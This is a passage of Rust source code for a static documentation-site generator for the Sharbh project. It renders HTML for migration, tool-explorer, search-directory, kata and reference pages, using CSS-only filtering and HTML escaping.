<li>Share self-hosted threads safely: <code>srx delta share thread-1 --relay https://relay.example.org</code></li>\
</ol>\n\
<p><a class=\"btn\" href=\"{}\">Zed &amp; Delta Hub {}</a> <a class=\"btn\" href=\"{}\">Zed Parity Guide {}</a> <a class=\"btn\" href=\"{}\">Zed Settings Schema</a> <a class=\"btn\" href=\"{}\">Delta RPC Schema</a> <a class=\"btn\" href=\"{}\">Workflows {}</a> <a class=\"btn\" href=\"{}\">Downloads {}</a></p>\n",
        resolver.href("/zed/"),
        icon("arrow-right"),
        resolver.href("/docs/guides/zed/"),
        icon("arrow-right"),
        resolver.href("/schema/zed-settings.json"),
        resolver.href("/schema/delta-rpc.json"),
        resolver.href("/workflows/"),
        icon("arrow-right"),
        resolver.href("/downloads/"),
        icon("arrow-right"),
    );
    insert(
        "/migrate/zed/",
        "Zed & Delta Migration",
        "Side-by-side parity, fail-closed .zed/ import, live DeltaLog RPCs, and self-hosted migration guide from Zed and Zed Delta to Sharbh.",
        &migrate_zed_body,
    );

    static_files.insert("llms.txt".to_owned(), build_llms_txt(data, &p, resolver));
    static_files.insert(
        "install.sh".to_owned(),
        crate::installers::render_install_sh(),
    );
    static_files.insert(
        "install.ps1".to_owned(),
        crate::installers::render_install_ps1(),
    );
    static_files.insert(
        "rss.xml".to_owned(),
        render_changelog_rss(&data.changelog_md, resolver, &data.facts.version),
    );
    if mode == BuildMode::Full {
        static_files.insert("llms-full.txt".to_owned(), build_llms_full_txt(data));
    }

    let not_found = format!(
        "<h1>404 — Page Not Found</h1>\n<p>Return to <a href=\"{}\">Home</a>, <a href=\"{}\">Docs Hub</a>, <a href=\"{}\">Interactive Drills</a>, or <a href=\"{}\">Tool Explorer</a>.</p>\n",
        resolver.href("/"),
        resolver.href("/docs/"),
        resolver.href("/learn/play/"),
        resolver.href("/tools/")
    );
    insert("/404.html", "Not Found", "Page not found.", &not_found);
    pages.insert("/docs/".to_owned(), docs_meta_html);
    pages.insert("/".to_owned(), home_meta_html);
    pages.insert("/tools/".to_owned(), tools_meta_html);
    pages.insert("/learn/studio/".to_owned(), studio_meta_html);

    emit_doc_section(
        &ctx,
        data,
        &p,
        &route_map,
        "Guides",
        p.guides,
        &data.guide_docs,
        pages,
    );
    emit_doc_section(
        &ctx,
        data,
        &p,
        &route_map,
        "Principles",
        p.principles,
        &data.principles_docs,
        pages,
    );
    emit_doc_section(
        &ctx,
        data,
        &p,
        &route_map,
        "Specs",
        p.specs,
        &data.specs_docs,
        pages,
    );
    emit_doc_section(
        &ctx,
        data,
        &p,
        &route_map,
        "ADRs",
        p.adr,
        &data.adr_docs,
        pages,
    );
    emit_doc_section(
        &ctx,
        data,
        &p,
        &route_map,
        "Features",
        p.features,
        &data.feature_docs,
        pages,
    );
    emit_doc_section(
        &ctx,
        data,
        &p,
        &route_map,
        "Research",
        p.research,
        &data.research_briefs,
        pages,
    );
    insert_facet_pages(
        data,
        SiteTarget::Website,
        resolver,
        git_sha,
        "/tools",
        dossier_link_mode,
        pages,
    );
    if mode == BuildMode::Full {
        emit_audit_dossiers(&ctx, data, &route_map, "/tools", "/docs/guides/gtm/", pages)?;
    }
    emit_contain_routes(&ctx, data, &p, pages);
    emit_showcase_route(&ctx, data, &p, pages);
    Ok(())
}

fn render_tool_explorer(
    data: &SiteData,
    resolver: &UrlResolver,
    prefix: &str,
    gtm_guide_route: &str,
    heading: &str,
    lead: &str,
    link_mode: DossierLinkMode,
) -> String {
    let mut s = format!(
        "<h1>{} ({} Tools)</h1>\n<p class=\"lead\">{}</p>\n",
        html_escape(heading),
        data.tools.len(),
        html_escape(lead)
    );
    s.push_str("<div class=\"grid grid-4\">\n\
<div class=\"card\"><span class=\"status-pill status-pill--accent\">Supersede</span><p class=\"muted\">Build first-party Rust replacement.</p></div>\n\
<div class=\"card\"><span class=\"status-pill status-pill--info\">Foundation</span><p class=\"muted\">Reuse permissive crate or open spec.</p></div>\n\
<div class=\"card\"><span class=\"status-pill status-pill--ok\">Interop</span><p class=\"muted\">Optional external target only.</p></div>\n\
<div class=\"card\"><span class=\"status-pill status-pill--danger\">Disqualified</span><p class=\"muted\">Excluded from code/runtime linkage.</p></div>\n\
</div>\n");
    s.push_str(&format!(
        "<div class=\"card gtm-banner\">\
<div><strong>{}/{} Tools Audited Across 6 Strategic Frameworks</strong>\
<p class=\"muted\">SWOT, STRIDE, TCO, JTBD, FMEA, and Go-to-Market (GTM).</p></div>\
<a class=\"btn\" href=\"{}\">Master GTM Strategy {}</a>\
</div>\n",
        data.six_framework_tool_count,
        data.tools.len(),
        resolver.href(gtm_guide_route),
        icon("arrow-right"),
    ));
    s.push_str("<div class=\"tools-stage\">\n");
    s.push_str("<input class=\"filter-input\" type=\"radio\" name=\"v\" id=\"v-all\" checked>");
    for id in ["sup", "fnd", "int", "dis"] {
        s.push_str(&format!(
            "<input class=\"filter-input\" type=\"radio\" name=\"v\" id=\"v-{id}\">"
        ));
    }
    s.push_str(
        "<div class=\"filter-bar\">\
<label class=\"filter-pill\" for=\"v-all\">All</label>\
<label class=\"filter-pill\" for=\"v-sup\">Supersede</label>\
<label class=\"filter-pill\" for=\"v-fnd\">Foundation</label>\
<label class=\"filter-pill\" for=\"v-int\">Interop</label>\
<label class=\"filter-pill\" for=\"v-dis\">Disqualified</label></div>\n",
    );
    s.push_str("<input class=\"filter-input\" type=\"radio\" name=\"t\" id=\"t-all\" checked>");
    for (id, _) in SUBTRACK_DEFS {
        s.push_str(&format!(
            "<input class=\"filter-input\" type=\"radio\" name=\"t\" id=\"t-{id}\">"
        ));
    }
    s.push_str("<details class=\"track-filter-drawer\"><summary>Filter by sub-track (20 tracks)</summary><div class=\"filter-bar filter-bar-tracks\"><label class=\"filter-pill\" for=\"t-all\">All Tracks</label>");
    for (id, label) in SUBTRACK_DEFS {
        s.push_str(&format!(
            "<label class=\"filter-pill\" for=\"t-{id}\">{}</label>",
            html_escape(label)
        ));
    }
    s.push_str("</div></details>\n");
    let (table_html, letters) = render_tools_table_indexed(&data.tools, resolver, link_mode, true);
    s.push_str(&table_html);
    s.push_str("<div class=\"tools-match-bar\"><span>Showing <span class=\"tools-match-val\"></span> tools</span><nav class=\"az-strip\" aria-label=\"Jump by letter\">");
    for ch in letters {
        s.push_str(&format!(
            "<a class=\"az-link\" href=\"#letter-{ch}\">{}</a>",
            ch.to_ascii_uppercase()
        ));
    }
    s.push_str("</nav></div>\n</div>\n");
    s.push_str("<h2>Static Facet Permalinks</h2>\n<div class=\"filter-bar\">");
    for tier in ["supersede", "foundation", "interop", "disqualified"] {
        s.push_str(&format!(
            "<a class=\"badge-pill\" href=\"{}\">{tier}</a>",
            resolver.href(&format!("{prefix}/verdict/{tier}/"))
        ));
    }
    for (id, _) in SUBTRACK_DEFS {
        s.push_str(&format!(
            "<a class=\"badge-pill\" href=\"{}\">track-{id}</a>",
            resolver.href(&format!("{prefix}/track/{id}/"))
        ));
    }
    s.push_str("</div>\n");
    s
}

fn render_tools_table(
    rows: &[ToolRow],
    resolver: &UrlResolver,
    link_mode: DossierLinkMode,
) -> String {
    render_tools_table_indexed(rows, resolver, link_mode, false).0
}

fn truncate_chars(raw: &str, max: usize) -> String {
    let trimmed = raw.trim();
    if trimmed.chars().count() > max {
        let mut out: String = trimmed.chars().take(max).collect();
        out.push_str("...");
        out
    } else {
        trimmed.to_owned()
    }
}

struct SearchEntry {
    kind_code: &'static str,
    kind_label: &'static str,
    pill_class: &'static str,
    title: String,
    meta: String,
    href: String,
    external: bool,
}

fn render_search_directory(
    target: SiteTarget,
    data: &SiteData,
    p: &DocPrefix,
    resolver: &UrlResolver,
    link_mode: DossierLinkMode,
) -> String {
    let mut entries = Vec::with_capacity(
        data.tools.len()
            + data.adr_docs.len()
            + data.specs_docs.len()
            + data.principles_docs.len()
            + data.guide_docs.len()
            + data.feature_docs.len()
            + data.research_briefs.len()
            + data.catalog.papers.len(),
    );

    for r in &data.tools {
        let (href, external) = match link_mode {
            DossierLinkMode::GitHub => (
                format!(
                    "https://github.com/Tantrh/sharbh/blob/main/{}",
                    r.dossier_path
                ),
                true,
            ),
            DossierLinkMode::LocalAudit => (resolver.href(&format!("/audit/{}/", r.slug)), false),
            DossierLinkMode::LocalTools => (resolver.href(&format!("/tools/{}/", r.slug)), false),
        };
        entries.push(SearchEntry {
            kind_code: "dos",
            kind_label: "Dossier",
            pill_class: "status-pill--accent",
            title: r.name.clone(),
            meta: format!("{} · {}", r.verdict, r.subtrack_id),
            href,
            external,
        });
    }
    for d in &data.adr_docs {
        entries.push(SearchEntry {
            kind_code: "adr",
            kind_label: "ADR",
            pill_class: "status-pill--info",
            title: d.title.clone(),
            meta: truncate_chars(&d.summary, 64),
            href: resolver.href(&format!("{}/{}/", p.adr, d.slug)),
            external: false,
        });
    }
    for d in &data.specs_docs {
        entries.push(SearchEntry {
            kind_code: "spc",
            kind_label: "Spec",
            pill_class: "status-pill--ok",
            title: d.title.clone(),
            meta: truncate_chars(&d.summary, 64),
            href: resolver.href(&format!("{}/{}/", p.specs, d.slug)),
            external: false,
        });
    }
    for d in &data.principles_docs {
        entries.push(SearchEntry {
            kind_code: "gui",
            kind_label: "Principle",
            pill_class: "status-pill--accent",
            title: d.title.clone(),
            meta: truncate_chars(&d.summary, 64),
            href: resolver.href(&format!("{}/{}/", p.principles, d.slug)),
            external: false,
        });
    }
    for d in &data.guide_docs {
        let route = if target == SiteTarget::Website && d.slug == "roadmap" {
            "/roadmap/".to_owned()
        } else {
            format!("{}/{}/", p.guides, d.slug)
        };
        entries.push(SearchEntry {
            kind_code: "gui",
            kind_label: "Guide",
            pill_class: "status-pill--info",
            title: d.title.clone(),
            meta: truncate_chars(&d.summary, 64),
            href: resolver.href(&route),
            external: false,
        });
    }
    for d in &data.feature_docs {
        let route = if target == SiteTarget::Website && d.slug == "matrix" {
            "/matrix/".to_owned()
        } else {
            format!("{}/{}/", p.features, d.slug)
        };
        entries.push(SearchEntry {
            kind_code: "fea",
            kind_label: "Feature",
            pill_class: "status-pill--ok",
            title: d.title.clone(),
            meta: truncate_chars(&d.summary, 64),
            href: resolver.href(&route),
            external: false,
        });
    }
    for d in &data.research_briefs {
        entries.push(SearchEntry {
            kind_code: "res",
            kind_label: "Brief",
            pill_class: "status-pill--info",
            title: d.title.clone(),
            meta: truncate_chars(&d.summary, 64),
            href: resolver.href(&format!("{}/{}/", p.research, d.slug)),
            external: false,
        });
    }
    for paper in &data.catalog.papers {
        let year: String = paper.published.chars().take(4).collect();
        entries.push(SearchEntry {
            kind_code: "pap",
            kind_label: "Paper",
            pill_class: "status-pill--info",
            title: paper.title.clone(),
            meta: format!("{} · {year}", paper.domain),
            href: sanitize_external_url(&paper.abs_url),
            external: true,
        });
    }

    entries.sort_by(|a, b| {
        a.title
            .to_ascii_lowercase()
            .cmp(&b.title.to_ascii_lowercase())
            .then_with(|| a.kind_code.cmp(b.kind_code))
            .then_with(|| a.href.cmp(&b.href))
    });

    let total = entries.len();
    let breadcrumb = match target {
        SiteTarget::Website => format!(
            "<p class=\"breadcrumb\"><a href=\"{}\">Home</a> / <a href=\"{}\">Docs</a> / Search</p>\n",
            resolver.href("/"),
            resolver.href("/docs/")
        ),
        SiteTarget::GhPages => format!(
            "<p class=\"breadcrumb\"><a href=\"{}\">Home</a> / Search</p>\n",
            resolver.href("/")
        ),
    };

    let mut s = format!(
        "{breadcrumb}\
<h1>Unified Corpus Search Directory ({total} Items)</h1>\n\
<p class=\"lead\">Filter across dossiers, ADRs, specs, guides, features, and verified papers with pure CSS and zero JavaScript. Use browser find (Ctrl+F or Cmd+F) for instant text search.</p>\n\
<div class=\"search-stage\">\n"
    );

    let filters: [(&str, &str, usize); 8] = [
        ("all", "All", total),
        ("dos", "Dossiers", data.tools.len()),
        ("adr", "ADRs", data.adr_docs.len()),
        ("spc", "Specs", data.specs_docs.len()),
        (
            "gui",
            "Guides &amp; Principles",
            data.guide_docs.len() + data.principles_docs.len(),
        ),
        ("fea", "Features", data.feature_docs.len()),
        ("res", "Briefs", data.research_briefs.len()),
        ("pap", "Papers", data.catalog.papers.len()),
    ];
    for (idx, (code, _, _)) in filters.iter().enumerate() {
        let checked = if idx == 0 { " checked" } else { "" };
        s.push_str(&format!(
            "<input class=\"filter-input\" type=\"radio\" name=\"sk\" id=\"sk-{code}\"{checked}>"
        ));
    }
    s.push_str("<div class=\"filter-bar\">");
    for (code, label, count) in filters {
        s.push_str(&format!(
            "<label class=\"filter-pill\" for=\"sk-{code}\">{label} ({count})</label>"
        ));
    }
    s.push_str("</div>\n<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Kind</th><th>Title</th><th>Summary</th></tr></thead><tbody>\n");

    let mut seen_letters = std::collections::BTreeSet::new();
    for e in &entries {
        let row_id = e
            .title
            .chars()
            .find(|c| c.is_ascii_alphabetic())
            .map(|c| c.to_ascii_lowercase())
            .filter(|c| seen_letters.insert(*c))
            .map(|c| format!(" id=\"letter-{c}\""))
            .unwrap_or_default();
        let rel = if e.external {
            " rel=\"noopener noreferrer\" target=\"_blank\""
        } else {
            ""
        };
        s.push_str(&format!(
            "<tr{row_id} data-k=\"{}\"><td><span class=\"status-pill {}\">{}</span></td><td><a href=\"{}\"{rel}>{}</a></td><td>{}</td></tr>\n",
            e.kind_code,
            e.pill_class,
            e.kind_label,
            html_escape(&e.href),
            html_escape(&e.title),
            html_escape(&e.meta)
        ));
    }
    s.push_str("</tbody></table></div>\n");
    s.push_str("<div class=\"tools-match-bar\"><span>Showing <span class=\"search-match-val\"></span> items &middot; Press Ctrl+F or Cmd+F to filter</span><nav class=\"az-strip\" aria-label=\"Jump by letter\">");
    for ch in seen_letters {
        s.push_str(&format!(
            "<a class=\"az-link\" href=\"#letter-{ch}\">{}</a>",
            ch.to_ascii_uppercase()
        ));
    }
    s.push_str("</nav></div>\n</div>\n");
    if !data.ref_facts.cmds.is_empty()
        || !data.ref_facts.crates.is_empty()
        || !data.ref_facts.diags.is_empty()
        || !data.ref_facts.envs.is_empty()
    {
        let ref_href = resolver.href("/reference/");
        let tb_href = resolver.href("/learn/troubleshooting/");
        s.push_str("<!--email_off-->\n");
        s.push_str("<section id=\"reference-symbols\">\n");
        s.push_str("<h2>Reference Symbols (CLI, Crates, Diagnostics, Environment)</h2>\n");
        s.push_str("<p class=\"muted\">Flat browser-searchable index (Ctrl+F / Cmd+F). Zero JavaScript.</p>\n");
        s.push_str("<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Kind</th><th>Symbol</th><th>Summary</th></tr></thead><tbody>\n");
        for c in &data.ref_facts.cmds {
            let label = format!("{} {}", c.bin, c.subcmd);
            s.push_str(&format!(
                "<tr><td>CLI</td><td><a href=\"{ref_href}#cmd-{}\"><code>{}</code></a></td><td>{}</td></tr>\n",
                html_escape(&c.id),
                html_escape(&label),
                html_escape(&c.summary),
            ));
        }
        for k in &data.ref_facts.crates {
            s.push_str(&format!(
                "<tr><td>Crate</td><td><a href=\"{ref_href}#crate-{}\"><code>{}</code></a></td><td>{}</td></tr>\n",
                html_escape(&k.name),
                html_escape(&k.name),
                html_escape(&k.summary),
            ));
        }
        for d in &data.ref_facts.diags {
            let fix_link = if d.code == "STE-001" {
                format!(" (<a href=\"{tb_href}#STE-001\">fix</a>)")
            } else {
                String::new()
            };
            s.push_str(&format!(
                "<tr><td>Diag</td><td><a href=\"{ref_href}#diag-{}\"><code>{}</code></a></td><td>{}{fix_link}</td></tr>\n",
                html_escape(&d.code),
                html_escape(&d.code),
                html_escape(&d.summary),
            ));
        }
        for e in &data.ref_facts.envs {
            s.push_str(&format!(
                "<tr><td>Env</td><td><a href=\"{ref_href}#env-{}\"><code>{}</code></a></td><td>{}</td></tr>\n",
                html_escape(&e.name),
                html_escape(&e.name),
                html_escape(&e.summary),
            ));
        }
        let katas_href = resolver.href("/learn/katas/");
        for k in &data.katas {
            s.push_str(&format!(
                "<tr><td>Kata</td><td><a href=\"{katas_href}#kata-{}\"><code>{}</code></a></td><td>{}</td></tr>\n",
                html_escape(&k.id),
                html_escape(&k.id),
                html_escape(&k.summary),
            ));
        }
        s.push_str("</tbody></table></div>\n</section>\n<!--/email_off-->\n");
    }
    s.push_str(render_tantrh_cross_links());
    s
}

fn render_learn_katas(target: SiteTarget, data: &SiteData, resolver: &UrlResolver) -> String {
    let home = html_escape(&resolver.href("/"));
    let (parent_href, parent_label) = match target {
        SiteTarget::Website => (html_escape(&resolver.href("/learn/")), "Learn"),
        SiteTarget::GhPages => (html_escape(&resolver.href("/reference/")), "Reference"),
    };
    let mut s = format!(
        "<!--email_off-->\n<p class=\"breadcrumb\"><a href=\"{home}\">Home</a> / <a href=\"{parent_href}\">{parent_label}</a> / Katas</p>\n\
<h1>Sharbh Onboarding Katas</h1>\n\
<p class=\"lead\">Practice Sharbh invariants locally with <code>cargo xtask learn</code>. Edits live in gitignored <code>.srx/learn-scratch/&lt;id&gt;/</code> to keep <code>git status</code> clean (not an OS security sandbox).</p>\n\
<pre><code>cargo xtask learn list\ncargo xtask learn next\ncargo xtask learn check --all</code></pre>\n\
<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Kata</th><th>Track</th><th>Verifier</th><th>Expected Fail</th><th>Summary &amp; Hint</th><th>Commands</th></tr></thead><tbody>\n"
    );
    for k in &data.katas {
        s.push_str(&format!(
            "<tr id=\"kata-{}\"><td><code>{}</code><br>{}</td><td>{}<br><span class=\"muted\">{}</span></td><td><code>{}</code></td><td><code>{}</code></td><td>{}<br><span class=\"muted\">Hint: {}</span></td><td><code>cargo xtask learn start {}</code><br><code>cargo xtask learn check {}</code></td></tr>\n",
            html_escape(&k.id),
            html_escape(&k.id),
            html_escape(&k.title),
            html_escape(&k.track),
            html_escape(&k.difficulty),
            html_escape(&k.verifier),
            html_escape(&k.expected_fail_signature),
            html_escape(&k.summary),
            html_escape(&k.hint),
            html_escape(&k.id),
            html_escape(&k.id),
        ));
    }
    let (play_href, play_label) = match target {
        SiteTarget::Website => (
            html_escape(&resolver.href("/learn/play/")),
            "Sharbh 3D Labs Hub",
        ),
        SiteTarget::GhPages => (
            html_escape(&resolver.href("/games/")),
            "Sharbh Interactive Games",
        ),
    };
    s.push_str(&format!(
        "</tbody></table></div>\n<p class=\"muted\">Practice concepts interactively in the <a href=\"{play_href}\">{play_label}</a>.</p>\n<!--/email_off-->\n"
    ));
    s
}

fn render_tantrh_cross_links() -> &'static str {
    "<section id=\"tantrh-portals\">\n\
<h2>Tantrh Reference and Search Portals</h2>\n\
<ul>\n\
<li><a href=\"https://shulni.dev/reference/\" rel=\"noopener noreferrer\" target=\"_blank\">Shulni Reference</a> &middot; <a href=\"https://shulni.dev/docs/search/\" rel=\"noopener noreferrer\" target=\"_blank\">Shulni Search</a></li>\n\
<li><a href=\"https://prangri.dev/reference/\" rel=\"noopener noreferrer\" target=\"_blank\">Prangri Reference</a> &middot; <a href=\"https://prangri.dev/docs/search/\" rel=\"noopener noreferrer\" target=\"_blank\">Prangri Search</a></li>\n\
<li><a href=\"https://mandrh.dev/reference/\" rel=\"noopener noreferrer\" target=\"_blank\">Mandrh Reference</a> &middot; <a href=\"https://mandrh.dev/docs/search/\" rel=\"noopener noreferrer\" target=\"_blank\">Mandrh Search</a></li>\n\
</ul>\n\
</section>\n"
}

fn render_reference_page(
    p: &DocPrefix,
    mode: BuildMode,
    data: &SiteData,
    resolver: &UrlResolver,
) -> String {
    let rf = &data.ref_facts;
    let ver = if rf.version.is_empty() {
        data.facts.version.as_str()
    } else {
        rf.version.as_str()
    };
    let full_links = if mode == BuildMode::Full {
        format!(
            "<li><a href=\"{}\">llms-full.txt</a> — Full normative Markdown corpus (excludes competitor dossiers).</li>\n\
<li><a href=\"{}\">rss.xml</a> — Changelog RSS 2.0 feed.</li>\n",
            resolver.href("/llms-full.txt"),
            resolver.href("/rss.xml")
        )
    } else {
        String::new()
    };
    let learn_link = format!(
        "<li><a href=\"{}\">Cookbook: Check Health and Wrap Commands</a> — Step-by-step shipped workflow.</li>\n\
<li><a href=\"{}\">Cookbook: Audit Policy and Verify Katas</a> — Baseline Cedar policy and kata checks.</li>\n\
<li><a href=\"{}\">Cookbook: Verify Docs, Citations, and Flagship Budgets</a> — Docs, citation, and flagship gates.</li>\n\
<li><a href=\"{}\">Cookbook: Build and Verify the Static Portal</a> — Agent sync and portal unit tests.</li>\n\
<li><a href=\"{}\">Cookbook: Ship Your First Signed PR in 15 Minutes</a> — Worktree, hooks, katas, and DCO commit loop.</li>\n\
<li><a href=\"{}\">Sharbh Troubleshooting Guide</a> — Exact error, cause, fix, and verify cards.</li>\n",
        resolver.href("/learn/cookbook-wrap/"),
        resolver.href("/learn/cookbook-policy/"),
        resolver.href("/learn/cookbook-verify/"),
        resolver.href("/learn/cookbook-site/"),
        resolver.href("/learn/cookbook-pr/"),
        resolver.href("/learn/troubleshooting/"),
    );
    let mut s = format!(
        "<p class=\"breadcrumb\"><a href=\"{}\">Home</a> / Reference</p>\n\
<h1>Source-Verified Reference (v{})</h1>\n\
<p class=\"lead\">Generated from <code>.srx/reference-facts.yaml</code> with zero JavaScript. Use Ctrl+F or Cmd+F to jump directly to any command, crate, diagnostic, or environment variable.</p>\n\
<p class=\"btn-row\">\
<a class=\"btn\" href=\"#cli\">CLI ({})</a> \
<a class=\"btn\" href=\"#crates\">Crates ({})</a> \
<a class=\"btn\" href=\"#diagnostics\">Diagnostics ({})</a> \
<a class=\"btn\" href=\"#env\">Env ({})</a> \
<a class=\"btn\" href=\"#governance\">Governance</a>\
</p>\n<!--email_off-->\n",
        resolver.href("/"),
        html_escape(ver),
        rf.cmds.len(),
        rf.crates.len(),
        rf.diags.len(),
        rf.envs.len(),
    );

    s.push_str("<section id=\"cli\"><h2>CLI Commands</h2>\n<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Command</th><th>Flags</th><th>Summary</th></tr></thead><tbody>\n");
    for c in &rf.cmds {
        let label = format!("{} {}", c.bin, c.subcmd);
        let flags = if c.flags.is_empty() {
            "—"
        } else {
            c.flags.as_str()
        };
        s.push_str(&format!(
            "<tr id=\"cmd-{}\"><td><code>{}</code></td><td><code>{}</code></td><td>{}</td></tr>\n",
            html_escape(&c.id),
            html_escape(&label),
            html_escape(flags),
            html_escape(&c.summary),
        ));
    }
    s.push_str("</tbody></table></div></section>\n");

    s.push_str("<section id=\"crates\"><h2>Workspace Crates</h2>\n<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Crate</th><th>Zero-Dep</th><th>Summary</th></tr></thead><tbody>\n");
    for k in &rf.crates {
        s.push_str(&format!(
            "<tr id=\"crate-{}\"><td><code>{}</code></td><td>{}</td><td>{}</td></tr>\n",
            html_escape(&k.name),
            html_escape(&k.name),
            html_escape(&k.zero_dep),
            html_escape(&k.summary),
        ));
    }
    s.push_str("</tbody></table></div></section>\n");

    s.push_str("<section id=\"diagnostics\"><h2>Diagnostics</h2>\n<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Code</th><th>Subsystem</th><th>Kind</th><th>Auto-Fix</th><th>Summary</th></tr></thead><tbody>\n");
    for d in &rf.diags {
        s.push_str(&format!(
            "<tr id=\"diag-{}\"><td><code>{}</code></td><td>{}</td><td>{}</td><td>{}</td><td>{}</td></tr>\n",
            html_escape(&d.code),
            html_escape(&d.code),
            html_escape(&d.subsystem),
            html_escape(&d.kind),
            html_escape(&d.auto_fix),
            html_escape(&d.summary),
        ));
    }
    s.push_str("</tbody></table></div></section>\n");

    s.push_str("<section id=\"env\"><h2>Environment Variables</h2>\n<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Variable</th><th>Status</th><th>Summary</th></tr></thead><tbody>\n");
    for e in &rf.envs {
        s.push_str(&format!(
            "<tr id=\"env-{}\"><td><code>{}</code></td><td>{}</td><td>{}</td></tr>\n",
            html_escape(&e.name),
            html_escape(&e.name),
            html_escape(&e.status),
            html_escape(&e.summary),
        ));
    }
    s.push_str("</tbody></table></div></section>\n<!--/email_off-->\n");

    let vyuha_family_count = THEME_FAMILIES.iter().filter(|f| f.1 != "hc").count();
    let theme_count = THEME_FAMILIES.len() * 2;
    let state_count = theme_count * 2;
    s.push_str(&format!(
        "<section id=\"governance\"><h2>Repository Reference and Governance</h2>\n<ul>\n\
{learn_link}\
<li><a href=\"{}\">AGENTS.md (in-site)</a> — Workspace rules and ASD-STE100 standard.</li>\n\
<li><a href=\"{}\">Brand Design System (in-site)</a> — {} Vyuha families + HC ({} polarity themes, {} CVD states) and {} community packs.</li>\n\
{full_links}\
<li><a href=\"https://github.com/Tantrh/sharbh/blob/main/CONTRIBUTING.md\" rel=\"noopener noreferrer\" target=\"_blank\">CONTRIBUTING.md</a> — Signed commit policy.</li>\n\
<li><a href=\"https://github.com/Tantrh/sharbh/blob/main/SECURITY.md\" rel=\"noopener noreferrer\" target=\"_blank\">SECURITY.md</a> — Disclosure policy.</li>\n\
</ul></section>\n",
        resolver.href(&format!("{}/agents/", p.guides)),
        resolver.href(&format!("{}/design-system/", p.guides)),
        vyuha_family_count,
        theme_count,
        state_count,
        data.community_themes.len(),
    ));
    s.push_str(render_tantrh_cross_links());
    s
}

fn render_tools_table_indexed(
    rows: &[ToolRow],
    resolver: &UrlResolver,
    link_mode: DossierLinkMode,
    emit_anchors: bool,
) -> (String, Vec<char>) {
    let mut s = String::from(
        "<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Tool</th><th>Verdict</th><th>Track</th><th>Frameworks</th><th>License</th><th>Dossier</th></tr></thead><tbody>\n",
    );
    let mut seen_letters = std::collections::BTreeSet::new();
    for r in rows {
        let pill = match r.verdict_code {
            "sup" => "status-pill--accent",
            "fnd" => "status-pill--info",
            "int" => "status-pill--ok",
            _ => "status-pill--danger",
        };
        let (href, label) = match link_mode {
            DossierLinkMode::GitHub => (
                format!(
                    "https://github.com/Tantrh/sharbh/blob/main/{}",
                    r.dossier_path
                ),
                "README",
            ),
            DossierLinkMode::LocalAudit => {
                (resolver.href(&format!("/audit/{}/", r.slug)), "Dossier")
            }
            DossierLinkMode::LocalTools => {
                (resolver.href(&format!("/tools/{}/", r.slug)), "Dossier")
            }
        };
        let row_id = if emit_anchors {
            r.slug
                .chars()
                .find(|c| c.is_ascii_alphabetic())
                .map(|c| c.to_ascii_lowercase())
                .filter(|c| seen_letters.insert(*c))
                .map(|c| format!(" id=\"letter-{c}\""))
                .unwrap_or_default()
        } else {
            String::new()
        };
        s.push_str(&format!(
            "<tr{row_id} data-v=\"{}\" data-t=\"{}\"><td>{}</td><td><span class=\"status-pill {pill}\">{}</span></td><td>{}</td><td class=\"nowrap\">{}/6</td><td>{}</td><td><a href=\"{}\">{label}</a></td></tr>\n",
            r.verdict_code,
            r.subtrack_id,
            html_escape(&r.name),
            html_escape(&r.verdict),
            html_escape(r.subtrack_id),
            r.framework_count,
            html_escape(&r.license),
            html_escape(&href)
        ));
    }
    s.push_str("</tbody></table></div>\n");
    (s, seen_letters.into_iter().collect())
}

fn insert_facet_pages(
    data: &SiteData,
    target: SiteTarget,
    resolver: &UrlResolver,
    git_sha: &str,
    prefix: &str,
    link_mode: DossierLinkMode,
    pages: &mut BTreeMap<String, String>,
) {
    let ctx = ShellCtx {
        target,
        resolver,
        data,
        git_sha,
    };
    for (tier_slug, code, label) in [
        ("supersede", "sup", "Supersede"),
        ("foundation", "fnd", "Foundation"),
        ("interop", "int", "Interop"),
        ("disqualified", "dis", "Disqualified"),
    ] {
        let filtered: Vec<ToolRow> = data
            .tools
            .iter()
            .filter(|t| t.verdict_code == code)
            .cloned()
            .collect();
        let route = format!("{prefix}/verdict/{tier_slug}/");
        let title = format!("{label} Tools — Clean-Room Verdict");
        let desc = format!(
            "All {} tools classified as {label} in the Sharbh clean-room audit.",
            filtered.len()
        );
        let body = format!(
            "<p class=\"breadcrumb\"><a href=\"{}\">All Tools</a> / {label}</p>\n<h1>{label} Tools ({})</h1>\n{}",
            resolver.href(&format!("{prefix}/")),
            filtered.len(),
            render_tools_table(&filtered, resolver, link_mode)
        );
        pages.insert(
            route.clone(),
            page_shell(&ctx, &route, &title, &desc, &body),
        );
    }
    for (id, label) in SUBTRACK_DEFS {
        let filtered: Vec<ToolRow> = data
            .tools
            .iter()
            .filter(|t| t.subtrack_id == *id)
            .cloned()
            .collect();
        let route = format!("{prefix}/track/{id}/");
        let title = format!("{label} — Tool Sub-Track");
        let desc = format!(
            "All {} tools in Sharbh clean-room sub-track {label}.",
            filtered.len()
        );
        let body = format!(
            "<p class=\"breadcrumb\"><a href=\"{}\">All Tools</a> / {}</p>\n<h1>{} ({} Tools)</h1>\n{}",
            resolver.href(&format!("{prefix}/")),
            html_escape(label),
            html_escape(label),
            filtered.len(),
            render_tools_table(&filtered, resolver, link_mode)
        );
        pages.insert(
            route.clone(),
            page_shell(&ctx, &route, &title, &desc, &body),
        );
    }
}

fn render_dossier_framework_header(toc: &[TocItem], md: &str, gtm_guide_href: &str) -> String {
    let mut swot_slug: Option<&str> = None;
    let mut stride_slug: Option<&str> = None;
    let mut tco_slug: Option<&str> = None;
    let mut jtbd_slug: Option<&str> = None;
    let mut fmea_slug: Option<&str> = None;
    let mut gtm_slug: Option<&str> = None;

    for item in toc {
        if item.level != 2 {
            continue;
        }
        let lower = item.text.to_ascii_lowercase();
        if swot_slug.is_none() && lower.contains("swot") {
            swot_slug = Some(&item.slug);
        }
        if stride_slug.is_none() && (lower.contains("stride") || lower.contains("threat model")) {
            stride_slug = Some(&item.slug);
        }
        if tco_slug.is_none()
            && (lower.contains("competitive positioning")
                || lower.contains("unit economics")
                || lower.contains("tco"))
        {
            tco_slug = Some(&item.slug);
        }
